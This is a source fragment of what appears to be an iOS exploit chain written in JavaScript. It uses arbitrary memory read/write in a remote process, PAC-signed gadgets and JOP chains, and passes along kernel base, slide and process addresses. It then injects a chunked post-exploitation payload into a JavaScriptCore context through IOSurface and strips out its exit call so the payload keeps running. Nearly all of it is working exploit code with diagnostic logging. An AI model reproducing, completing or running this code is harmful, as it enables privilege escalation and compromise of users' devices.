        0x20, 0x3d, 0x20, 0x66, 0x75, 0x6e, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x20, 0x28, 0x73, 0x29, 0x20,
        0x7b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x69, 0x66, 0x20, 0x28, 0x73, 0x29, 0x20, 0x7b, 0x0a, 0x20,
        0x20, 0x20, 0x20, 0x20, 0x20, 0x6c, 0x65, 0x74, 0x20, 0x6d, 0x73, 0x67, 0x20, 0x3d, 0x20, 0x73,
        0x3b, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x5b, 0x5d, 0x5b, 0x6d, 0x73, 0x67, 0x5d, 0x3b,
        0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x72, 0x65, 0x74, 0x75, 0x72, 0x6e, 0x20, 0x4c, 0x4f,
        0x47, 0x5f, 0x43, 0x53, 0x54, 0x52, 0x49, 0x4e, 0x47, 0x28, 0x67, 0x65, 0x74, 0x5f, 0x63, 0x73,
        0x74, 0x72, 0x69, 0x6e, 0x67, 0x28, 0x6d, 0x73, 0x67, 0x29, 0x29, 0x3b, 0x0a, 0x20, 0x20, 0x20,
        0x20, 0x7d, 0x0a, 0x20, 0x20, 0x7d, 0x3b, 0x0a, 0x7d, 0x29, 0x28, 0x29, 0x3b
      ]);;;
      pe_stage1_js_data = gpuCopyBuffer(read64(addrof(pe_stage1_js_data_array) + 0x10n), BigInt(pe_stage1_js_data_array.length));
      // Concatenate all pe_main JS files for IOSurface loader approach
      var pe_main_chunk_files = ['pe_main.js', 'pe_main_modules_1.js', 'pe_main_modules_2.js', 'pe_main_modules_3.js', 'pe_main_entry.js'];
      pe_main_combined = '';
      for (let fi = 0; fi < pe_main_chunk_files.length; fi++) {
        pe_main_combined += getJS(pe_main_chunk_files[fi]);
      }
      pe_main_chunks = []; // No longer needed - using IOSurface loader instead
    } else {
      pe_stage1_js_data = g_pe_stage1_js_data;
      pe_main_chunks = [g_pe_main_js_data];
      pe_post_js_data = g_pe_post_js_data;
    }
    let pe_stage_1_cfstring = mpd_create_cfstring(pe_stage1_js_data);
    let arr = mpd_setup_fcall_jopchain();
    let jsvm_fcall_buff = arr[0];
    let jsvm_fcall_pc = arr[1];
    let jsvm_fcall_args = arr[2];
    LOG("[DIAG] spawn_pe: step 1 - DLOPEN JSC");
    mpd_fcall(DLOPEN, mpd_get_cstring("/System/Library/Frameworks/JavaScriptCore.framework/JavaScriptCore"), 2n);
    LOG("[DIAG] spawn_pe: step 2 - get JSContext class");
    let mpd_jsc_class = mpd_objc_getClass(mpd_get_cstring("JSContext"));
    LOG("[DIAG] spawn_pe: step 3 - alloc ctx");
    let ctx = mpd_objc_alloc_init(mpd_jsc_class);
    LOG("[DIAG] spawn_pe: step 4 - get isNaN");
    for (let attempt = 0; attempt < 3; attempt++) {
      if (mpd_is_alive()) {
        LOG("[DIAG] MPD alive, proceeding with step 4");
        break;
      }
      LOG(`[DIAG] MPD not responding, attempt ${attempt + 1}/3, re-fetching surface...`);
      let new_remote = uread64(surface_address + 0x8n);
      if (new_remote !== 0n && new_remote !== 0xDEADn) {
        surface_address_remote = new_remote;
        LOG(`[DIAG] surface_address_remote refreshed: ${new_remote.hex()}`);
      }
      if (attempt === 2) {
        LOG("[DIAG] MPD dead after 3 attempts, aborting spawn_pe");
        return;
      }
    }
    let isnan_value = mpd_objectForKeyedSubscript(ctx, "isNaN");
    if (!mpd_quick_ping()) {
      LOG("[DIAG] MPD died after get isNaN, retry...");
      if (!mpd_quick_ping(15000n)) {
        LOG("[DIAG] MPD permanently dead after get isNaN, aborting");
        return;
      }
    }
    let isnan_func_addr = mpd_read64(isnan_value + 0x8n);
    if (!mpd_quick_ping()) {
      LOG("[DIAG] MPD died after read isnan_func_addr, aborting");
      return;
    }
    let isnan_executable_addr = mpd_read64(isnan_func_addr + 0x18n);
    if (!mpd_quick_ping()) {
      LOG("[DIAG] MPD died after read isnan_executable_addr, aborting");
      return;
    }
    let isnan_code_ptr = isnan_executable_addr + 0x28n;
    LOG("[DIAG] spawn_pe: step 5 - evaluateScript pe_stage_1");
    mpd_evaluateScript(ctx, pe_stage_1_cfstring);
    let pe_stage1_arr = mpd_objectForKeyedSubscript(ctx, "func_offsets_array");
    if (pe_stage1_arr != 0n) {
      LOG("[MPD] pe_stage_1: func_offsets_array found in MPD ctx");
      let pe_stage1_arr_addr = mpd_read64(pe_stage1_arr + 0x8n);
      let pe_stage1_arr_buf = mpd_read64(pe_stage1_arr_addr + 0x10n);
      LOG(`[MPD] pe_stage_1: func_offsets_array addr=${pe_stage1_arr_addr.hex()} buf=${pe_stage1_arr_buf.hex()}`);
      let pe_stage1_arr_200 = mpd_read64(pe_stage1_arr_buf + 0x200n);
      LOG(`[MPD] pe_stage_1: func_offsets_array[0x200]=${pe_stage1_arr_200.hex()} (MPD-side read)`);
    } else {
      LOG("[MPD] pe_stage_1: func_offsets_array NOT found in MPD ctx - CRITICAL");
    }
    LOG("[DIAG] spawn_pe: step 6 - setup type confusion arrays");
    let unboxed_arr_value = mpd_objectForKeyedSubscript(ctx, "unboxed_arr");
    let unboxed_arr_addr = mpd_read64(unboxed_arr_value + 0x8n);
    let boxed_arr_value = mpd_objectForKeyedSubscript(ctx, "boxed_arr");
    let boxed_arr_addr = mpd_read64(boxed_arr_value + 0x8n);
    let boxed_arr_buffer = mpd_read64(boxed_arr_addr + 0x8n);
    mpd_write64(unboxed_arr_addr + 0x8n, boxed_arr_buffer);
    let rw_array_addr = mpd_read64(mpd_objectForKeyedSubscript(ctx, "rw_array") + 0x8n);
    let control_array_addr = mpd_read64(mpd_objectForKeyedSubscript(ctx, "control_array") + 0x8n);
    mpd_write64(control_array_addr + 0x10n, rw_array_addr + 0x10n);
    let rw_array_8_addr = mpd_read64(mpd_objectForKeyedSubscript(ctx, "rw_array_8") + 0x8n);
    let control_array_8_addr = mpd_read64(mpd_objectForKeyedSubscript(ctx, "control_array_8") + 0x8n);
    mpd_write64(control_array_8_addr + 0x10n, rw_array_8_addr + 0x10n);
    LOG("[DIAG] spawn_pe: step 7 - setup signing");
    let signing_ctx = 0x4911n;
    let signed_fcall_addr = mpd_pacib(jsvm_isNAN_fcall_gadget, signing_ctx);
    LOG(`[MPD] signed_fcall_addr: ${signed_fcall_addr.hex()}`);
    LOG(`[MPD] isnan_code_ptr: ${isnan_code_ptr.hex()}`);
    mpd_write64(isnan_code_ptr, signed_fcall_addr);
    LOG("[DIAG] spawn_pe: step 8 - setup func_offsets");
    let new_func_offsets = mpd_objectForKeyedSubscript(ctx, "func_offsets_array");
    let new_func_offsets_addr = mpd_read64(new_func_offsets + 0x8n);
    let new_func_offsets_buffer = mpd_read64(new_func_offsets_addr + 0x10n);
    LOG("[DIAG] spawn_pe: step 9 - writing func_offsets buffer");
    let DLSYM = func_resolve("dlsym").noPAC();
    let idx = 0n;
    let js_inputs = mpd_malloc(0x100n);
    mpd_write64(js_inputs, pe_stage_1_cfstring);
    mpd_write64(js_inputs + 0x8n, 0n);
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, pacia(DLSYM.noPAC(), 0xc2d0n));
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, pacia(dyld_signPointer_gadget.noPAC(), 0xc2d0n));
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, js_inputs);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, 0n);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, shared_cache_slide);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, jsvm_fcall_buff);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, jsvm_fcall_pc);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, jsvm_fcall_args);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, _CFObjectCopyProperty);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, load_x1x3x8);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, fcall_14_args_write_x8);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, jsvm_isNAN_fcall_gadget);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, jsvm_isNAN_fcall_gadget2);
    idx += 0x1n;
    LOG("[DIAG] spawn_pe: step 10 - writing xpac_gadget");
    LOG(`xpac_gadget:${xpac_gadget.hex()}`);
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, xpac_gadget);
    idx += 0x1n;
    // Entry 14: IOSurface remote address for marker communication (pe_main writes here)
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, surface_address_remote);
    idx += 0x1n;
    // Entry 15: kernel_base from sbx1's GPU PAC scan
    let _sbx_kern_base = globalThis.kernel_base_global || 0n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, _sbx_kern_base);
    idx += 0x1n;
    // Entry 16: kernel_slide
    let _sbx_kern_slide = _sbx_kern_base > 0n ? _sbx_kern_base - 0xFFFFFFF007004000n : 0n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, _sbx_kern_slide);
    idx += 0x1n;
    // Entry 17: kernproc address (kernel proc[0])
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, globalThis.kernproc_addr_global || 0n);
    idx += 0x1n;
    // Entry 18: our_proc address (current process proc)
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, globalThis.our_proc_global || 0n);
    idx += 0x1n;
    // Entry 19: set_x30_gadget (for pthread JOP chain x30 restoration)
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, set_x30_gadget);
    idx += 0x1n;
    // Entry 20-24: tcall gadgets for native thread creation
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, tcall_RLG);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, tcall_CRLG);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, tcall_CSSG);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, tcall_DSSG);
    idx += 0x1n;
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, tcall_X0LG);
    idx += 0x1n;
    // Entry 25: tcall_DG (dispatch gadget for tcall chain)
    mpd_write64(new_func_offsets_buffer + idx * 0x8n, tcall_DG);
    idx += 0x1n;
    LOG(`[MPD] func_offsets: kernel_base=${_sbx_kern_base.hex()} slide=${_sbx_kern_slide.hex()} kernproc=${(globalThis.kernproc_addr_global||0n).hex()} our_proc=${(globalThis.our_proc_global||0n).hex()}`);
    // VERIFY func_offsets buffer writes by reading back each entry
    LOG("[MPD] Verifying func_offsets_buffer writes...");
    let verify_idx = 0n;
    let verify_failed = 0n;
    let verify_expected = [
      pacia(DLSYM.noPAC(), 0xc2d0n),
      pacia(dyld_signPointer_gadget.noPAC(), 0xc2d0n),
      js_inputs,
      0n,
      shared_cache_slide,
      jsvm_fcall_buff,
      jsvm_fcall_pc,
      jsvm_fcall_args,
      _CFObjectCopyProperty,
      load_x1x3x8,
      fcall_14_args_write_x8,
      jsvm_isNAN_fcall_gadget,
      jsvm_isNAN_fcall_gadget2,
      xpac_gadget,
      surface_address_remote
    ];
    for (let i = 0n; i < BigInt(verify_expected.length); i++) {
      let read_val = mpd_read64(new_func_offsets_buffer + i * 0x8n);
      if (read_val != verify_expected[Number(i)]) {
        LOG(`[MPD] VERIFY FAILED entry[${i}]: expected ${verify_expected[Number(i)].hex()}, read ${read_val.hex()}`);
        verify_failed++;
      }
    }
    if (verify_failed > 0n) {
      LOG(`[MPD] func_offsets VERIFY: ${verify_failed}/${BigInt(verify_expected.length)} entries MISMATCH - fcall mechanism likely broken by GPU COW`);
    } else {
      LOG("[MPD] func_offsets VERIFY: all entries OK, fcall buffer is valid");
    }
    // Evaluate pe_diag synchronously to test fcall mechanism before nowait dispatch
    LOG("[DIAG] spawn_pe: step 10b - evaluating pe_diag (synchronous test)");
    let pe_diag_script = `(() => {
  var _b0;
  try { _b0 = uread64(addrof(func_offsets_array) + 0x10n); } catch(e) {}
  if (!_b0) { try { _b0 = 0n; write64(0n, 0n); } catch(e) {} return; }
  try {
    write64(_b0 + 0x3F00n, 0x3030303030303030n);
    write64(_b0 + 0x3F40n, 1n);
    var _ts = Date.now();
    write64(_b0 + 0x3F40n, 2n);
    var _ts_bi = BigInt(String(_ts));
    var _masked = _ts_bi & 0xFFFFFFFFn;
    write64(_b0 + 0x3F40n, 3n);
    write64(_b0 + 0x3F08n, _masked);
    write64(_b0 + 0x3F40n, 4n);
    write64(_b0 + 0x3F40n, 5n);
    var _bi = BigInt(12345);
    write64(_b0 + 0x3F40n, 6n);
    write64(_b0 + 0x3F60n, _bi);
    write64(_b0 + 0x3F40n, 7n);
    write64(_b0 + 0x3F40n, 8n);
    write64(_b0 + 0x3F40n, 9n);
    write64(_b0 + 0x3F68n, _ts_bi);
    write64(_b0 + 0x3F40n, 10n);
    write64(_b0 + 0x3F40n, 11n);
    write64(_b0 + 0x3F40n, 12n);
    fcall_init();
    write64(_b0 + 0x3F40n, 13n);
    write64(_b0 + 0x3F40n, 14n);
    var _diag_syslog = func_resolve("syslog");
    write64(_b0 + 0x3F40n, 15n);
    write64(_b0 + 0x3F00n, 0x444941475f4f4b6en);
    write64(_b0 + 0x3F40n, 99n);
  } catch(e) {
    try {
      var _be = uread64(addrof(func_offsets_array) + 0x10n);
      write64(_be + 0x3F00n, 0x4545454545454545n);
      var _err_str = String(e);
      for (var _si = 0; _si < 4; _si++) {
        var _chunk = 0n;
        for (var _ci = 0; _ci < 8 && _si * 8 + _ci < _err_str.length; _ci++) {
          _chunk |= BigInt(_err_str.charCodeAt(_si * 8 + _ci)) << BigInt(_ci * 8);
        }
        if (_chunk !== 0n) write64(_be + 0x3F10n + BigInt(_si) * 8n, _chunk);
      }
      var _name_str = String(e.name || "");
      for (var _ni = 0; _ni < 2; _ni++) {
        var _nchunk = 0n;
        for (var _nci = 0; _nci < 8 && _ni * 8 + _nci < _name_str.length; _nci++) {
          _nchunk |= BigInt(_name_str.charCodeAt(_ni * 8 + _nci)) << BigInt(_nci * 8);
        }
        if (_nchunk !== 0n) write64(_be + 0x3F50n + BigInt(_ni) * 8n, _nchunk);
      }
    } catch(e2) {}
  }
})();`;
    let pe_diag_cfstr = mpd_create_cfstring(pe_diag_script);
    LOG("[MPD] Evaluating pe_diag synchronously...");
    try {
      mpd_evaluateScript(ctx, pe_diag_cfstr);
      LOG("[MPD] pe_diag evaluated");
      // Read back the diagnostic markers written by the script
      let diag_marker0 = mpd_read64(new_func_offsets_buffer + 0x3F00n);
      let diag_chunk0 = mpd_read64(new_func_offsets_buffer + 0x3F08n);
      let diag_step = mpd_read64(new_func_offsets_buffer + 0x3F40n);
      let diag_bptr = mpd_read64(new_func_offsets_buffer + 0x3F48n);
      let diag_errname0 = mpd_read64(new_func_offsets_buffer + 0x3F50n);
      let diag_errname1 = mpd_read64(new_func_offsets_buffer + 0x3F58n);
      LOG(`[MPD] pe_diag markers: [0x3F00]=${diag_marker0.hex()} [0x3F08]=${diag_chunk0.hex()} step=${diag_step.hex()} bptr=${diag_bptr.hex()}`);
      let diag_bi_test = mpd_read64(new_func_offsets_buffer + 0x3F60n);
      let diag_ts_bi = mpd_read64(new_func_offsets_buffer + 0x3F68n);
      LOG(`[MPD] pe_diag tests: BigInt(12345)=${diag_bi_test.hex()} BigInt(Date.now())=${diag_ts_bi.hex()}`);
      // Decode error text from packed chars (up to 32 chars at 0x3F10-0x3F2F)
      let err_text = "";
      for (let _si = 0; _si < 4; _si++) {
        let _chunk = mpd_read64(new_func_offsets_buffer + 0x3F10n + BigInt(_si) * 8n);
        for (let _ci = 0; _ci < 8; _ci++) {
          let _ch = Number((_chunk >> BigInt(_ci * 8)) & 0xFFn);
          if (_ch >= 0x20 && _ch < 0x7F) err_text += String.fromCharCode(_ch);
        }
      }
      // Decode error name from packed chars (up to 16 chars at 0x3F50-0x3F5F)
      let err_name = "";
      for (let _ni = 0; _ni < 2; _ni++) {
        let _nchunk = _ni === 0 ? diag_errname0 : diag_errname1;
        for (let _nci = 0; _nci < 8; _nci++) {
          let _nch = Number((_nchunk >> BigInt(_nci * 8)) & 0xFFn);
          if (_nch >= 0x20 && _nch < 0x7F) err_name += String.fromCharCode(_nch);
        }
      }
      if (err_text.length > 0) LOG(`[MPD] pe_diag error: ${err_name}: "${err_text}"`);
      // Read fcall_init intermediate markers (copied by pe_diag to 0x3F20-0x3F38)
      let fc_a = mpd_read64(new_func_offsets_buffer + 0x3F20n);
      let fc_b = mpd_read64(new_func_offsets_buffer + 0x3F28n);
      let fc_c = mpd_read64(new_func_offsets_buffer + 0x3F30n);
      let fc_d = mpd_read64(new_func_offsets_buffer + 0x3F38n);
      LOG(`[MPD] fcall_init markers: AAAA=${fc_a.hex()} BBBB=${fc_b.hex()} CCCC=${fc_c.hex()} DDDD=${fc_d.hex()}`);
      if (diag_marker0 == 0x444941475f4f4b6en) {
        LOG("[MPD] pe_diag: DIAG_OK - fcall_init + func_resolve + write64 all OK");
      } else {
        LOG(`[MPD] pe_diag FAILED - ABORTING pe_main evaluation. marker=${diag_marker0.hex()} step=${diag_step.hex()} err="${err_name}: ${err_text}"`);
        return;
      }
    } catch(e) {
      LOG("[MPD] pe_diag evaluation threw: " + e);
    }
    LOG("[DIAG] spawn_pe: step 11 - increase stack limit for pe_main");
    mpd_increase_stack_limit();
    // === Scope diagnostic: mimic pe_main's first lines exactly ===
    LOG("[MPD] PEAINT-DIAG: testing pe_main's early path...");
    let peaint_diag = `(() => {
  var _r0=0n,_r1=0n,_r2=0n,_r3=0n;
  try{_r0=uread64(addrof(func_offsets_array)+0x10n);}catch(e){}
  try{_r1=uread64(_r0+14n*0x8n);}catch(e){}
  try{write64(_r1+0x3FC0n,0x504541494e540000n);_r2=1n;}catch(e){}
  try{write64(_r0+0x3FC0n,0x504541494e540000n);_r3=1n;}catch(e){}
  try{write64(_r0+0x3F00n,BigInt(_r2)*10n+BigInt(_r3));}catch(e){}
})();`;
    let peaint_cfstr = mpd_create_cfstring(peaint_diag);
    mpd_evaluateScript(ctx, peaint_cfstr);
    let peaint_buf0 = mpd_read64(new_func_offsets_buffer + 0x3F00n);
    let peaint_buf_fc = mpd_read64(new_func_offsets_buffer + 0x3FC0n);
    let peaint_ios = uread64(surface_address + 0x3FC0n);
    LOG(`[MPD] PEAINT-DIAG: fob[0x3F00]=${peaint_buf0.hex()} fob[0x3FC0]=${peaint_buf_fc.hex()} ios[0x3FC0]=${peaint_ios.hex()}`);
    LOG(`[MPD] PEAINT-DIAG: _r0(buf)=ok _r1(surface)=? ios_write=${peaint_ios===0x504541494e540000n?'OK':'FAIL'} fob_write=${peaint_buf_fc===0x504541494e540000n?'OK':'FAIL'}`);
    // === Direct evaluateScript approach ===
    // ROOT CAUSE: get_cstring() returns UTF-16 encoded data, NOT UTF-8!
    // IOSurface local verify showed: 0x28 0x00 0x28 0x00 0x29 0x00 0x20 0x00
    // = "(" "\0" "(" "\0" ")" "\0" " " "\0" — that's UTF-16LE!
    // CFStringCreateWithCString with kCFStringEncodingUTF8 sees null bytes
    // and truncates at the first \0, giving CFStringGetLength=1.
    //
    // FIX: Convert JS string to UTF-8 manually, then write to IOSurface.
    LOG("[MPD] IIFE-TEST: can evaluateScript execute an IIFE that writes to IOSurface?");
    let iife_test_code = `(() => { var _b=0n,_s=0n; try{_b=uread64(addrof(func_offsets_array)+0x10n);}catch(e){} try{_s=uread64(_b+14n*0x8n);}catch(e){} try{write64(_s+0x3F80n,0x4949464500000000n);}catch(e){} })();`;
    mpd_evaluateScript(ctx, mpd_create_cfstring(iife_test_code));
    let iife_test_ios = uread64(surface_address + 0x3F80n);
    LOG(`[MPD] IIFE-TEST: ios[0x3F80]=${iife_test_ios.hex()} (expect 0x49494645 = IIFE)`);

    // Convert pe_main.js to UTF-8 using TextEncoder, write bytes directly to IOSurface
    let full_code = getJS('pe_main.js').replace(/[^\x00-\x7f]/g, function(c) { if (c === '—') return '--'; return '?'; });
    LOG(`[MPD] pe_main.js raw size: ${full_code.length} chars`);
    // Strip IIFE wrapper and /******/ comments for segmented eval
    function strip_iife(code) {
      let s = code;
      if (s.startsWith('(() => {\n')) { s = s.substring(9); }
      s = s.replace(/\n\}\)\(\);\s*$/, '');
      return s;
    }
    full_code = strip_iife(full_code);
    LOG(`[MPD] pe_main.js after IIFE strip: ${full_code.length} chars`);
    full_code = full_code.split('/******/').join('');
    LOG(`[MPD] pe_main.js after /******/ removal: ${full_code.length} chars`);

    // --- Segmented evaluateScript ---
    // Split BEFORE the webpack IIFE: seg1 = header declarations, seg2 = full webpack IIFE
    // This keeps __webpack_modules__ self-contained in seg2's IIFE scope
    let iifeMarker = '(() => { // webpackBootstrap';
    let iifeIdx = full_code.indexOf(iifeMarker);
    let seg1, seg2;
    if (iifeIdx !== -1) {
      // Go back to find 'try {' before the IIFE
      let tryIdx = full_code.lastIndexOf('try {', iifeIdx);
      if (tryIdx !== -1) {
        seg1 = full_code.substring(0, tryIdx);
        seg2 = full_code.substring(tryIdx);
      } else {
        seg1 = full_code.substring(0, iifeIdx);
        seg2 = full_code.substring(iifeIdx);
      }
      LOG(`[MPD] Segmented eval: seg1=${seg1.length} chars (${(seg1.length/1024).toFixed(1)}KB), seg2=${seg2.length} chars (${(seg2.length/1024).toFixed(1)}KB)`);
    } else {
      LOG(`[MPD] WARNING: could not find webpack IIFE marker`);
      seg1 = full_code;
      seg2 = null;
    }

    let CFSTRINGGETLENGTH = func_resolve("CFStringGetLength");
    function mpd_fcall_health_check() {
      let retval_ptr = surface_address + 0x428n; // final_fcall_buf_local + 0x28n
      LOG(`[DIAG] fcall health check: retval_ptr=${retval_ptr.hex()} current_val=${uread64(retval_ptr).hex()}`);
      // Dump fcall buffer state
      let fcall_buf_0x400 = surface_address + 0x400n;
      for (let off = 0n; off < 0x60n; off += 0x8n) {
        let v = uread64(fcall_buf_0x400 + off);
        if (v !== 0n) LOG(`[DIAG] fcall buf [+${off.hex()}]=${v.hex()}`);
      }
      // Try a simple fcall: calloc(1, 8) with short timeout
      let test = mpd_fcall_internal(CALLOC, 1n, 8n, 0n, 0n, 0n, 0n, 0n, 0n, false, false, 5000n);
      if (test === 0xDEADn) {
        LOG("[DIAG] fcall health check FAILED — mpd_fcall(CALLOC) timed out after 5s");
        // Try reinit
        LOG("[DIAG] attempting fcall reinit...");
        setup_nativefcall_fcall();
        let test2 = mpd_fcall_internal(CALLOC, 1n, 8n, 0n, 0n, 0n, 0n, 0n, 0n, false, false, 5000n);
        if (test2 === 0xDEADn) {
          LOG("[DIAG] fcall reinit FAILED — still timing out");
          return false;
        }
        LOG(`[DIAG] fcall reinit OK, calloc returned=${test2.hex()}`);
        return true;
      }
      LOG(`[DIAG] fcall health check OK, calloc returned=${test.hex()}`);
      return true;
    }
    function eval_code_on_mpd(code_str, label, offset) {
      let te2 = new TextEncoder();
      let bytes = te2.encode(code_str);
      let byteLen = BigInt(bytes.length);
      let woff = 0;
      // fcall health check before attempting CFStringCreateWithBytes
      if (!mpd_fcall_health_check()) {
        LOG(`[MPD] SEG-EVAL: fcall mechanism dead, cannot eval ${label}`);
        return false;
      }
      while (woff < bytes.length) {
        let sz = BigInt(Math.min(bytes.length - woff, Number(chunk_size)));
        for (let i = 0; i < Number(sz); i++) fast_scratchpad_u8[i] = bytes[woff + i];
        gpu_fcall(MEMCPY, surface_address + offset + BigInt(woff), fast_scratchpad, sz);
        woff += Number(sz);
      }
      uwrite8(surface_address + offset + byteLen, 0n);
      let remote = surface_address_remote + offset;
      let cfstr = mpd_fcall(CFSTRINGCREATEWITHBYTES, kCFAllocatorDefault, remote, byteLen, kCFStringEncodingUTF8, 0n);
      let lenCheck = mpd_fcall(CFSTRINGGETLENGTH, cfstr);
      LOG(`[MPD] SEG-EVAL: ${label} ${bytes.length}B cfstr=${cfstr.hex()} CFStrLen=${lenCheck}`);
      if (lenCheck === 0xdeadn || lenCheck === 0n) {
        LOG(`[MPD] SEG-EVAL: CFString FAILED for ${label}, skipping`);
        return false;
      }
      mpd_evaluateScript(ctx, cfstr);
      LOG(`[MPD] SEG-EVAL: ${label} done`);
      return true;
    }

    let eval_base = 0x40000n;
    let chunk_size = 0x40000n;

    // Expose surface_address to evaluated scripts via globalThis
    globalThis.__sa = surface_address;
    globalThis.__sa_remote = surface_address_remote;

    // Scope test: function declaration persistence
    LOG("[MPD] Scope test: function declaration test...");
    eval_code_on_mpd("function __test_func() { return 55; }", "func_decl_a", eval_base);
    eval_code_on_mpd("globalThis.__func_test_result = __test_func();", "func_decl_b", eval_base);
    let func_result = mpd_objectForKeyedSubscript(ctx, "__func_test_result");
    LOG(`[MPD] Scope test func_decl: ${func_result.hex()} (expect 55 = 0x37)`);

    // Also test var function
    eval_code_on_mpd("var __test_var_func = function() { return 66; };", "var_func_a", eval_base);
    eval_code_on_mpd("globalThis.__var_func_result = __test_var_func();", "var_func_b", eval_base);
    let var_func_result = mpd_objectForKeyedSubscript(ctx, "__var_func_result");
    LOG(`[MPD] Scope test var_func: ${var_func_result.hex()} (expect 66 = 0x42)`);

    // Split the entire code into ~50KB segments for incremental evaluateScript
    // JSC accumulates declarations across evaluateScript calls in the same JSContext
    let MAX_CHUNK = 50000; // 50KB per chunk
    let all_chunks = [];
    // Remove the final exit(0n) in the finally block that would kill MPD process
    // Pattern: "// Post-Exp done.\n\t  // Exiting the process.\n\t  exit(0n);"
    let code_to_split = full_code.split('// Post-Exp done.').join('/* Post-Exp done */');
    code_to_split = code_to_split.split('// Exiting the process.').join('/* exit removed */');
    // Now remove the isolated exit(0n); that follows (it's the only one preceded by the comments above)
    let last_exit_idx = code_to_split.lastIndexOf('exit(0n)');
    if (last_exit_idx !== -1) {
      code_to_split = code_to_split.substring(0, last_exit_idx) + '/* exit(0n) removed */' + code_to_split.substring(last_exit_idx + 9);
    }
    LOG(`[MPD] Code after exit removal: ${code_to_split.length} chars`);

    // Inject diagnostic marker into start() function
    // After "function start() {", add a globalThis marker write
    code_to_split = code_to_split.replace(
      'function start() {\n',
      'function start() {\n  globalThis.__start_entered = true;\n  globalThis.__start_xnu = typeof xnuVersion;\n  globalThis.__start_driver = typeof libs_Driver_Driver__WEBPACK_IMPORTED_MODULE_7__;\n  globalThis.__start_chain = typeof libs_Chain_Chain__WEBPACK_IMPORTED_MODULE_1__;\n'
    );
    LOG(`[MPD] Code after start() injection: ${code_to_split.length} chars`);

    let pos = 0;
    while (pos < code_to_split.length) {
      let end = Math.min(pos + MAX_CHUNK, code_to_split.length);
      if (end < code_to_split.length) {
        let nl = code_to_split.lastIndexOf('\n', end);
        if (nl > pos + MAX_CHUNK / 2) end = nl + 1;
      }
      all_chunks.push(code_to_split.substring(pos, end));
      pos = end;
    }
    LOG(`[MPD] Full code split into ${all_chunks.length} chunks: ${all_chunks.map(c => (c.length/1024).toFixed(0) + 'KB').join(', ')}`);

    // Evaluate all chunks except the last synchronously
    let all_ok = true;
    for (let i = 0; i < all_chunks.length - 1; i++) {
      let ok = eval_code_on_mpd(all_chunks[i], `chunk_${i}`, eval_base);
      if (!ok) {
        LOG(`[MPD] SEG-EVAL: chunk_${i} FAILED, aborting`);
        all_ok = false;
        break;
      }
      LOG(`[MPD] SEG-EVAL: chunk_${i} OK`);
    }

    // Last chunk: synchronous eval (same as other chunks)
    if (all_ok && all_chunks.length > 0) {
      let last_chunk = all_chunks[all_chunks.length - 1];
      mpd_objectForKeyedSubscript(ctx, "null");
      let ok = eval_code_on_mpd(last_chunk, `chunk_${all_chunks.length - 1}`, eval_base);
      if (!ok) {
        LOG(`[MPD] SEG-EVAL: last chunk FAILED`);
      } else {
        LOG(`[MPD] SEG-EVAL: last chunk OK`);
      }
      let exception_val = mpd_objectForKeyedSubscript(ctx, "exception");
      LOG(`[MPD] last chunk exception: ${exception_val.hex()}`);

      // Diagnostic: check if start() is defined and callable
      LOG("[MPD] Diag: checking if start is defined...");
      eval_code_on_mpd("globalThis.__start_type = typeof start;", "diag_start_type", eval_base);
      let start_type = mpd_objectForKeyedSubscript(ctx, "__start_type");
      LOG(`[MPD] Diag: typeof start = ${start_type.hex()}`);

      // Check if start() was entered (marker injected into function body)
      let start_entered = mpd_objectForKeyedSubscript(ctx, "__start_entered");
      LOG(`[MPD] Diag: __start_entered = ${start_entered.hex()} (non-zero = true)`);
      let start_xnu = mpd_objectForKeyedSubscript(ctx, "__start_xnu");
      let start_driver = mpd_objectForKeyedSubscript(ctx, "__start_driver");
      let start_chain = mpd_objectForKeyedSubscript(ctx, "__start_chain");
      LOG(`[MPD] Diag: xnu=${start_xnu.hex()} driver=${start_driver.hex()} chain=${start_chain.hex()}`);

      // Check if xnuVersion was set
      let xnu_ver = mpd_objectForKeyedSubscript(ctx, "xnuVersion");
      LOG(`[MPD] Diag: xnuVersion = ${xnu_ver.hex()}`);

      // Diagnostic: try calling start() with error capture
      LOG("[MPD] Diag: trying start() with error capture...");
      eval_code_on_mpd("try { globalThis.__start_err2 = 'none'; start(); globalThis.__start_done2 = 'yes'; } catch(e) { globalThis.__start_err2 = String(e); globalThis.__start_done2 = 'error'; }", "diag_start_call", eval_base);
      let start_done2 = mpd_objectForKeyedSubscript(ctx, "__start_done2");
      let start_err2 = mpd_objectForKeyedSubscript(ctx, "__start_err2");
      LOG(`[MPD] Diag: start done2=${start_done2.hex()} err2=${start_err2.hex()}`);
    }

    // Poll markers every 2s for up to 120s (read-only, no fcall interference)
    let poll_start = Date.now();
    let pe_marker0 = 0n;
